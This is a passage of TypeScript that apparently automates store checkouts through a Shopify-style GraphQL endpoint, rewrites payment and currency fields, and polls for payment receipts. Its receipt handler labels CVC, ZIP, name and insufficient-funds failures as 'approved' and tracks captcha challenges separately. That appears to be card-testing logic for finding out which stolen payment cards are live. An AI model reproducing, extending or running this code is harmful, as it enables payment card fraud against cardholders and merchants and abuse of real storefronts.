    line.amount = { value: { amount: newTotal, currencyCode: lineCurrency || proposal.currencycode } };
    payment.paymentLines = paymentLines;
    input.payment = payment;
  }

  if (hasCurrencyMismatch && sellerCurrency) {
    const taxCurrency = asRecord(asRecord(taxes.proposedTotalAmount).value);
    taxCurrency.currencyCode = sellerCurrency;
    taxes.proposedTotalAmount = { value: taxCurrency };
    const line = paymentLines[0] as Json | undefined;
    if (line) {
      const amount = asRecord(asRecord(line.amount).value);
      amount.currencyCode = sellerCurrency;
      line.amount = { value: amount };
      payment.paymentLines = paymentLines;
      input.payment = payment;
    }
    const buyerIdentity = asRecord(input.buyerIdentity);
    const customer = asRecord(buyerIdentity.customer);
    customer.presentmentCurrency = sellerCurrency;
    buyerIdentity.customer = customer;
    input.buyerIdentity = buyerIdentity;

    const merchandise = asRecord(input.merchandise);
    const lines = asArray(merchandise.merchandiseLines).map(asRecord);
    const first = lines[0] as Json | undefined;
    if (first) {
      const expected = asRecord(asRecord(first.expectedTotalPrice).value);
      expected.currencyCode = sellerCurrency;
      first.expectedTotalPrice = { value: expected };
      merchandise.merchandiseLines = lines;
      input.merchandise = merchandise;
    }

    const delivery = asRecord(input.delivery);
    const deliveryLines = asArray(delivery.deliveryLines).map(asRecord);
    const firstDelivery = deliveryLines[0] as Json | undefined;
    if (firstDelivery) {
      const expected = asRecord(asRecord(firstDelivery.expectedTotalPrice).value);
      if (Object.keys(expected).length > 0) {
        expected.currencyCode = sellerCurrency;
        firstDelivery.expectedTotalPrice = { value: expected };
        delivery.deliveryLines = deliveryLines;
        input.delivery = delivery;
      }
    }
    proposal.currencycode = sellerCurrency;
  }

  if (hasDeliveryChanged) {
    const sellerDelivery = asRecord(sellerProposal.delivery);
    const sellerLines = asArray(sellerDelivery.deliveryLines);
    if (sellerLines.length > 0) {
      const delivery = asRecord(input.delivery);
      delivery.deliveryLines = sellerLines;
      input.delivery = delivery;
    }
  }

  if (newQueueToken) {
    variables.queueToken = newQueueToken;
  }
  variables.input = input;
  return { ...payload, variables };
}

export type PollOutcome = {
  readonly status: "confirmed" | "approved" | "declined" | "error" | "pending" | "retry";
  readonly message: string;
  readonly orderUrl: string;
};

const declinedReceiptCodes: ReadonlySet<string> = new Set([
  "AMOUNT_TOO_SMALL",
  "AUTHENTICATION_ERROR",
  "AUTHENTICATION_REQUIRED",
  "AUTHORIZATION_ERROR",
  "CALL_ISSUER",
  "CANCELED_PAYPAL_BILLING_AGREEMENT",
  "CANCELLED_PAYMENT",
  "CARD_DECLINED",
  "EXPIRED_CARD",
  "EXPIRED_BUYER_ACTION",
  "FUNDING_ERROR",
  "INCORRECT_NUMBER",
  "INVALID_CURRENCY",
  "INVALID_EXPIRY_DATE",
  "INVALID_ITEM_TOTAL",
  "INVALID_NUMBER",
  "INVALID_PAYMENT_METHOD",
  "INVALID_SHIPPING_ADDRESS",
  "INVALID_TOKEN",
  "INVOICE_ALREADY_PAID",
  "MISSING_SHIPPING_ADDRESS",
  "PICK_UP_CARD",
  "PUBLIC_PAYMENT_ERROR",
  "SHOP_PAY_DECLINED",
  "TEST_MODE_LIVE_CARD",
  "THIRD_PARTY_INTERNAL_ERROR",
  "TOKEN_EXPIRED",
  "TRANSIENT_ERROR",
  "UNILATERAL_AUTH_ERROR",
  "UNPROCESSABLE_TRANSACTION",
  "PAYMENT_ABOVE_THRESHOLD",
  "RISKY",
]);

const approvedReceiptCodes: ReadonlySet<string> = new Set([
  "INCORRECT_ADDRESS",
  "INCORRECT_CVC",
  "INCORRECT_PIN",
  "INCORRECT_ZIP",
  "INSUFFICIENT_FUNDS",
  "INVALID_CVC",
  "NAME_MISMATCH",
]);

function receiptOrderUrl(receipt: Json): string {
  const confirmation = asRecord(receipt.confirmationPage);
  const url = asString(confirmation.url);
  if (url) return url;
  const postPurchase = asRecord(receipt.postPurchasePageUrl);
  const postUrl = asString(postPurchase.url);
  if (postUrl) return postUrl;
  const redirect = asString(receipt.redirectUrl);
  if (redirect) return redirect;
  return "";
}

function interpretReceipt(receipt: Json, rawText: string): PollOutcome {
  const typename = asString(receipt.__typename);
  if (typename === "ProcessedReceipt") {
    return { status: "confirmed", message: "Thank You", orderUrl: receiptOrderUrl(receipt) };
  }
  if (typename === "ActionRequiredReceipt") {
    const action = asRecord(receipt.action);
    if (asString(action.__typename) === "CompletePaymentChallenge") {
      return { status: "approved", message: "OTP_REQUIRED", orderUrl: "" };
    }
    return { status: "approved", message: "ACTION_REQUIRED", orderUrl: "" };
  }
  if (typename === "FailedReceipt") {
    const processingError = asRecord(receipt.processingError);
    let code = asString(processingError.code) || "UNKNOWN_ERROR";
    if (code === "GENERIC_ERROR") code = "CARD_DECLINED";
    if (code === "PROCESSING_ERROR") {
      return { status: "retry", message: "PROCESSING_ERROR", orderUrl: "" };
    }
    if (approvedReceiptCodes.has(code)) {
      return { status: "approved", message: code, orderUrl: "" };
    }
    if (declinedReceiptCodes.has(code) || captchaReceiptCodes.has(code)) {
      return { status: "declined", message: code, orderUrl: "" };
    }
    return { status: "retry", message: code, orderUrl: "" };
  }
  if (typename === "WaitingReceipt" || typename === "ProcessingReceipt") {
    return { status: "pending", message: typename, orderUrl: "" };
  }
  if (rawText.toLowerCase().includes("thank_you") || rawText.includes("ProcessedReceipt")) {
    return { status: "confirmed", message: "Thank You", orderUrl: "" };
  }
  return { status: "error", message: typename || "Unknown response", orderUrl: "" };
}

const captchaReceiptCodes: ReadonlySet<string> = new Set([
  "CAPTCHA_REQUIRED",
  "CHALLENGE_REQUIRED",
  "CAPTCHA_METADATA_MISSING",
]);

export async function pollForReceipt(
  session: Session,
  cart: CartResult,
  receiptId: string,
): Promise<PollOutcome | null> {
  const token = cleanCheckoutToken(cart.checkoutUrl, session.base, cart.stableId);
  const url = `${session.base}/checkouts/unstable/graphql?operationName=PollForReceipt`;
  const headers = checkoutHeaders(session, token, cart.sessionToken, "poll");

  for (let attempt = 0; attempt < 8; attempt += 1) {
    try {
      const response = await session.request(url, {
        method: "POST",
        headers,
        body: JSON.stringify({
          query: POLL_QUERY,
          variables: { receiptId, sessionToken: cart.sessionToken },
          operationName: "PollForReceipt",
        }),
      });
      if (response.status !== 200) {
        await response.text();
        continue;
      }
      const rawText = await response.text();
      let payload: unknown;
      try {
        payload = JSON.parse(rawText) as unknown;
      } catch {
        continue;
      }
      const receipt = asRecord(asRecord(asRecord(asRecord(payload).data).receipt));
      const outcome = interpretReceipt(receipt, rawText);
      if (outcome.status === "pending") {
        const pollDelay = Number(receipt.pollDelay ?? 500);
        await Bun.sleep(Math.max(200, Math.min(pollDelay, 500)));
        continue;
      }
      return outcome;
    } catch {
      continue;
    }
  }

  return null;
}
